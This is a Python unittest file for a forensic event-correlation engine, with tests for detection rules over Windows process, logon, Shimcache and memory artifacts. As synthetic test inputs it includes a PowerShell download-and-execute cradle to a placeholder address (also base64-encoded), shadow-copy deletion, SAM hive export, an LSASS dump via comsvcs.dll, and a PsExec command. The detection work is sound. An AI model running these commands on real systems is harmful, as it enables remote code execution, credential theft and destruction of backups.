"""Review items left "partly" or "not fixed" (codex reviews b6/b7). One class per item:
the shape that was lost or over-claimed, and its benign look-alike. Synthetic values only.
"""
import base64
import datetime as dt
import os
import sys
import unittest
from unittest import mock

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate, keys, rules_detections, rules_process, schema, story  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402

from test_fusion_rules_identity import WIN, win, graph  # noqa: E402

EVTX = "DetectRaptor.Windows.Detection.Evtx"
PSL = "Windows.System.Pslist"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"
DAY = {"start": "2026-03-01T00:00:00Z", "end": "2026-03-02T00:00:00Z"}


def _host(h):
    return {"_hostname": h, "_client_id": f"C.{h}"}


def _evtx(rule, minute, cmd, h="WS40"):
    return {"EventTime": f"2026-03-01T10:{minute:02d}:00Z", "Computer": h, "Channel": "Security",
            "EventID": 4688, "Detection": {"Name": rule},
            "EventData": {"NewProcessName": cmd.split(" ")[0], "CommandLine": cmd},
            "Message": "A new process has been created.", **_host(h)}


def _fuse(data, floor="medium", errors=None, window=None):
    ents, rels = map_agentic(data, run_id="r1")
    return correlate.assemble("c", [(ents, rels)], ["r1"], min_severity=floor, errors=errors, window=window)


def _titled(g, text):
    return [f for f in g.findings if text in f.title]


class ARulePassThatFailsIsReported(unittest.TestCase):                 # L1
    """rules_process/_detections/_identity failures only printed a traceback: the case
    never said its analysis was partial."""

    def _data(self):
        return {PSL: [{"Pid": 20, "Ppid": 4, "Name": "svchost.exe", "Exe": "C:\\Users\\Public\\svchost.exe",
                       "CommandLine": "svchost.exe", "CreateTime": "2026-03-01T08:00:00Z", **_host("WS01")},
                      {"Pid": 30, "Ppid": 4, "Name": "bad.exe", "Exe": "C:\\Users\\Public\\bad.exe",
                       "CommandLine": "bad.exe", "CreateTime": "2026-03-01T08:00:00Z", **_host("WS01")}]}

    def test_each_rule_module_failure_is_an_assembly_error(self):
        for mod in (rules_process, rules_detections):
            errs = []
            with mock.patch.object(mod, "derive", side_effect=RuntimeError("boom")):
                _fuse(self._data(), errors=errs)
            name = mod.__name__.rsplit(".", 1)[-1]
            self.assertTrue([x for x in errs if f"rule pass {name} failed" in x["where"]
                             and "boom" in x["error"]], (name, errs))

    def test_one_bad_process_does_not_stop_the_others(self):
        real = rules_process.os_name_tier

        def tier(name, exe):
            if name == "bad.exe":
                raise ValueError("odd attr")
            return real(name, exe)
        errs = []
        with mock.patch.object(rules_process, "os_name_tier", side_effect=tier):
            g = _fuse(self._data(), errors=errs)
        self.assertEqual(["high"], [f.severity for f in _titled(g, "svchost.exe running outside its Windows folder")])
        self.assertTrue([x for x in errs if "rules_process" in x["where"] and "odd attr" in x["error"]], errs)


class SpreadTitleSaysWhatWasSeen(unittest.TestCase):                    # L5
    def _g(self, logon_on):
        g = schema.FusionGraph(case_id="c")
        hosts = ["asset:endpoint:h1", "asset:endpoint:h2"]
        for h in hosts:
            g.upsert(schema.Entity(id=h, type="asset", label=h.rsplit(":", 1)[1].upper(), attrs={"_assets": [h]}))
        g.upsert(schema.Entity(id="account:domain:corp\\alice", type="account", label="corp\\alice",
                               attrs={"_assets": hosts, "user": "alice"}))
        for h in logon_on:
            g.relate(schema.Relationship("account:domain:corp\\alice", h, "authenticated", ts="2026-03-01T10:00:00Z",
                                         attrs={"logon_type": "10", "event_id": 4624}))
        correlate._account_spread_findings(g)
        return [f for f in g.findings if f.kind == "cross_host"]

    def test_hosts_known_only_from_listings_are_not_called_logons(self):
        (f,) = self._g(["asset:endpoint:h1"])
        self.assertNotIn("logged on interactively or ran processes on 2", f.title)
        self.assertIn("1 with a logon or a process", f.title)
        (f,) = self._g([])
        self.assertIn("0 with a logon or a process", f.title)

    def test_two_hosts_with_logons_keep_the_title(self):
        (f,) = self._g(["asset:endpoint:h1", "asset:endpoint:h2"])
        self.assertEqual("Account 'corp\\alice' logged on interactively or ran processes on 2 hosts", f.title)


class ShimcacheIsPresenceNotExecution(unittest.TestCase):               # L6
    def _g(self, artifact):
        g = schema.FusionGraph(case_id="c")
        g.upsert(schema.Entity(id="asset:endpoint:h1", type="asset", label="H1", attrs={"_assets": ["asset:endpoint:h1"]}))
        g.upsert(schema.Entity(id="event:x", type="event", label="exec", attrs={
            "_assets": ["asset:endpoint:h1"], "artifact": artifact, "path": "C:\\Users\\Public\\tool.exe"}))
        return g

    def test_shimcache_and_appcompat_do_not_show_it_ran(self):
        for art in ("Windows.Registry.AppCompatCache", "DetectRaptor.Windows.Detection.Shimcache"):
            g = self._g(art)
            self.assertEqual({}, correlate._execution_records(g, "asset:endpoint:h1", {"tool.exe"}), art)
            self.assertNotIn(("asset:endpoint:h1", "c:\\users\\public\\tool.exe"),
                             {(a, p.lower()) for a, p in correlate._file_ran_index(g)}, art)

    def test_prefetch_and_amcache_still_do(self):
        for art in ("Windows.Forensics.Prefetch", "DetectRaptor.Windows.Detection.Amcache"):
            self.assertTrue(correlate._execution_records(self._g(art), "asset:endpoint:h1", {"tool.exe"}), art)


class SourceHostFromItsAddress(unittest.TestCase):                      # L8
    """A Kerberos network logon records no workstation name, only the address."""

    def _g(self, known):
        g = schema.FusionGraph(case_id="t")
        for h in ("asset:h1", "asset:h2", "asset:h3"):
            g.upsert(schema.Entity(id=h, type="asset", label=h.split(":")[1].upper()))
        a = "account:domain:corp\\alice"
        for who, ws, ip in known:     # other logons that pair a workstation name with its address
            g.relate(schema.Relationship(f"account:domain:corp\\{who}", "asset:h3", "authenticated",
                                         ts="2026-03-01T09:00:00Z",
                                         attrs={"logon_type": "3", "event_id": 4624, "workstation": ws, "src_ip": ip}))
        g.relate(schema.Relationship(a, "asset:h2", "authenticated", ts="2026-03-01T12:00:00Z",
                                     attrs={"logon_type": "3", "event_id": 4624, "src_ip": "10.0.0.11",
                                            "auth_package": "Kerberos"}))
        return story._relations(g)[1]["user:alice"]["asset:h2"]

    def test_an_address_one_case_host_uses_names_it(self):
        self.assertEqual("asset:h1", self._g([("bob", "H1", "10.0.0.11")])[0][1])

    def test_an_address_two_hosts_used_or_none_names_nobody(self):
        self.assertIsNone(self._g([])[0][1])
        self.assertIsNone(self._g([("bob", "H1", "10.0.0.11"), ("dave", "H3", "10.0.0.11")])[0][1])

    def test_loopback_names_nobody(self):
        g = schema.FusionGraph(case_id="t")
        for h in ("asset:h1", "asset:h2"):
            g.upsert(schema.Entity(id=h, type="asset", label=h.split(":")[1].upper()))
        for who, dst, ws in (("bob", "asset:h1", "H1"), ("alice", "asset:h2", None)):
            g.relate(schema.Relationship(f"account:domain:corp\\{who}", dst, "authenticated", ts="2026-03-01T09:00:00Z",
                                         attrs={"logon_type": "3", "event_id": 4624, "workstation": ws,
                                                "src_ip": "127.0.0.1"}))
        self.assertIsNone(story._relations(g)[1]["user:alice"]["asset:h2"][0][1])


class OneDefinitionOfPublic(unittest.TestCase):                         # L4
    def test_identity_rules_and_indicators_agree(self):
        for ip in ("203.0.113.7", "81.2.3.4", "10.0.0.5", "100.64.1.5"):
            g = graph({WIN: [win("eve", "SRV1", 4624, 10, ip=ip, ws="HOME", pkg="Negotiate", at=0)]})
            public = bool([f for f in g.findings if "from a public address" in f.title])
            self.assertEqual(keys.classify_indicator(ip) == "ip", public, ip)


class FirstUseOnTheLogsFirstDay(unittest.TestCase):                     # M6
    def _first(self, minutes):
        rows = [win("carol", "SRV1", 4624, 2, at=0),                     # the host's log starts here
                win("alice", "SRV1", 4624, 10, ip="10.0.0.11", ws="WKS1", at=minutes)]
        g = graph({WIN: rows})
        ix = correlate._logon_index(g)
        acct = next(e.id for e in g.by_type("account") if "alice" in e.id)
        return correlate._first_use(ix, acct, keys.asset_id("C.SRV1"), {"rdp"})

    def test_a_first_rdp_hours_after_the_log_starts_counts(self):
        self.assertIsNotNone(self._first(6 * 60))

    def test_a_logon_in_the_logs_first_hour_does_not(self):
        self.assertIsNone(self._first(20))

    def _spread(self, hours_in):
        """alice's first RDP to a DC whose log covers 8 days, `hours_in` after it begins."""
        g = schema.FusionGraph(case_id="c")
        for h, role in (("asset:endpoint:dc1", "domain controller"), ("asset:endpoint:ws1", None)):
            g.upsert(schema.Entity(id=h, type="asset", label=h.rsplit(":", 1)[1].upper(),
                                   attrs={"_assets": [h], **({"role": role} if role else {})}))
        g.upsert(schema.Entity(id="account:domain:corp\\alice", type="account", label="corp\\alice",
                               attrs={"_assets": ["asset:endpoint:dc1", "asset:endpoint:ws1"], "user": "alice"}))
        t0 = keys.to_utc_dt("2026-03-01T00:00:00Z")
        at = lambda hrs: (t0 + dt.timedelta(hours=hrs)).strftime("%Y-%m-%dT%H:%M:%SZ")  # noqa: E731
        for who, host, hrs in (("carol", "dc1", 0), ("dave", "dc1", 8 * 24), ("alice", "dc1", hours_in),
                               ("alice", "ws1", 1)):
            g.relate(schema.Relationship(f"account:domain:corp\\{who}", f"asset:endpoint:{host}", "authenticated",
                                         ts=at(hrs), attrs={"logon_type": "10", "event_id": 4624}))
        correlate._account_spread_findings(g)
        (f,) = [f for f in g.findings if f.kind == "cross_host"]
        return f

    def test_high_still_needs_a_day_of_log_before_the_first_use(self):
        f = self._spread(6)                            # a first use, too early in the log for high
        self.assertEqual("medium", f.severity)
        self.assertIn("T1021", f.mitre)
        self.assertIn("too early in them", f.summary)
        self.assertEqual("high", self._spread(50).severity)


class ContentOfAnUnfinishedRule(unittest.TestCase):                    # M8
    RULE = "Powershell encoded command - IN DEVELOPMENT"

    def test_an_encoded_cradle_under_an_unfinished_rule_is_found(self):
        b64 = base64.b64encode(CRADLE.encode("utf-16le")).decode()
        g = _fuse({EVTX: [_evtx(self.RULE, 0, f"{PS} -nop -w hidden -enc {b64}")]}, window=DAY)
        self.assertEqual(["high"], [f.severity for f in _titled(g, "PowerShell decodes to download-and-execute")])

    def test_recovery_and_credential_commands_under_it_are_found(self):
        for cmd, title in ((r"C:\Windows\System32\vssadmin.exe delete shadows /all /quiet", "Recovery-inhibiting"),
                           (r"C:\Windows\System32\reg.exe save HKLM\SAM C:\Users\Public\s.hiv", "Credential dumping")):
            g = _fuse({EVTX: [_evtx(self.RULE, 0, cmd)]}, window=DAY)
            self.assertEqual(["high"], [f.severity for f in _titled(g, title)], cmd)

    def test_a_harmless_encoded_command_stays_out(self):
        b64 = base64.b64encode(b"G\x00e\x00t\x00-\x00D\x00a\x00t\x00e\x00").decode()
        g = _fuse({EVTX: [_evtx(self.RULE, 0, f"{PS} -nop -enc {b64}")]}, window=DAY)
        self.assertEqual([], [f.title for f in g.findings])


class RuleDeclaredTechniques(unittest.TestCase):                        # H2 remainder
    ROWS = [("T1033-Whoami Execution", 0, r"C:\Windows\System32\whoami.exe /all"),
            ("T1087.002-Domain Group Discovery", 2, r'C:\Windows\System32\net.exe group "domain admins" /domain'),
            ("T1003.001-Lsass Dump", 5, r"C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll, "
                                        r"MiniDump 620 C:\Users\Public\l.dmp full"),
            ("T1003.002-Registry Hive Export", 7, r"C:\Windows\System32\reg.exe save HKLM\SAM C:\Users\Public\s.hiv"),
            ("T1569.002-PsExec Service Start", 11, r"C:\Users\Public\PsExec64.exe \\srv01 -s cmd.exe")]

    def test_the_rule_name_prefix_is_the_events_technique(self):
        ents, _ = map_agentic({EVTX: [_evtx(*r) for r in self.ROWS]}, run_id="r1")
        got = sorted(t for e in ents if e.type == "event" for t in e.attrs.get("rule_mitre") or [])
        self.assertEqual(["T1003.001", "T1003.002", "T1033", "T1087.002", "T1569.002"], got)
        # an id somewhere else in a name is a word in the title, not the rule's field
        ents, _ = map_agentic({EVTX: [_evtx("Use of T1059 style tooling", 0, "cmd.exe /c dir")]}, run_id="r1")
        self.assertFalse([e for e in ents if e.type == "event" and e.attrs.get("rule_mitre")])

    def test_the_high_burst_names_every_technique(self):
        g = _fuse({EVTX: [_evtx(*r) for r in self.ROWS]}, window=DAY)
        (burst,) = _titled(g, "Burst of 5 detections")
        self.assertEqual("high", burst.severity)
        self.assertEqual(["T1003", "T1033", "T1087", "T1569"], burst.mitre)

    def test_rule_names_alone_make_no_burst_and_no_medium_techniques(self):
        rows = [("T1033-Whoami Execution", 0, r"C:\Windows\System32\whoami.exe /all"),
                ("T1087.002-Domain Group Discovery", 2, r'C:\Windows\System32\net.exe group "domain admins" /domain'),
                ("T1567.002-Use of 32-bit LOLBINs", 4, r"C:\Windows\SysWOW64\expand.exe a.cab b")]
        g = _fuse({EVTX: [_evtx(*r) for r in rows]}, window=DAY)
        self.assertEqual([], _titled(g, "Burst of"))
        self.assertTrue(g.findings)
        self.assertEqual([], [m for f in g.findings for m in f.mitre])


class ScriptHostRuntimeMemory(unittest.TestCase):                       # codex b7: the PowerShell exemption
    """PowerShell with only a generic rule in executable private memory and a live socket to
    an address nothing flags (and that is not rare): kept at medium -- a generic heuristic in
    a JIT host and a socket are each weak -- but the row must not read as "this is normal"."""

    def _d(self):
        host = {"_client_id": "C.1", "_hostname": "PC1"}
        return {PSL: [{"Pid": 3300, "Ppid": 4, "Name": "powershell.exe", "Exe": PS, "CommandLine": PS,
                       "CreateTime": "2026-05-01T08:00:00Z", **host}],
                "Windows.Detection.Malfind": [{"ProcessName": "powershell.exe", "Pid": 3300, "Protection": "xrw",
                                               "CreateTime": "2026-05-01T08:00:00Z",
                                               "YaraHit": [{"Rule": "shellcode_get_eip"}], "SectionSize": 241664,
                                               **host}],
                "Windows.Network.Netstat": [{"Pid": 3300, "Name": "powershell.exe", "Family": "IPv4", "Type": "TCP",
                                             "Status": "ESTAB", "Laddr.IP": "10.0.0.5", "Laddr.Port": 50000,
                                             "Raddr.IP": "198.51.100.9", "Raddr.Port": 443,
                                             "Timestamp": "2026-05-01T08:30:00Z", **host}]}

    def test_medium_and_points_at_what_to_check(self):
        (f,) = [f for f in _fuse(self._d()).findings if "(3300)" in f.title]
        self.assertEqual("medium", f.severity)
        self.assertIn("loader", f.summary)
        self.assertIn("198.51.100.9", f.summary)


if __name__ == "__main__":
    unittest.main()
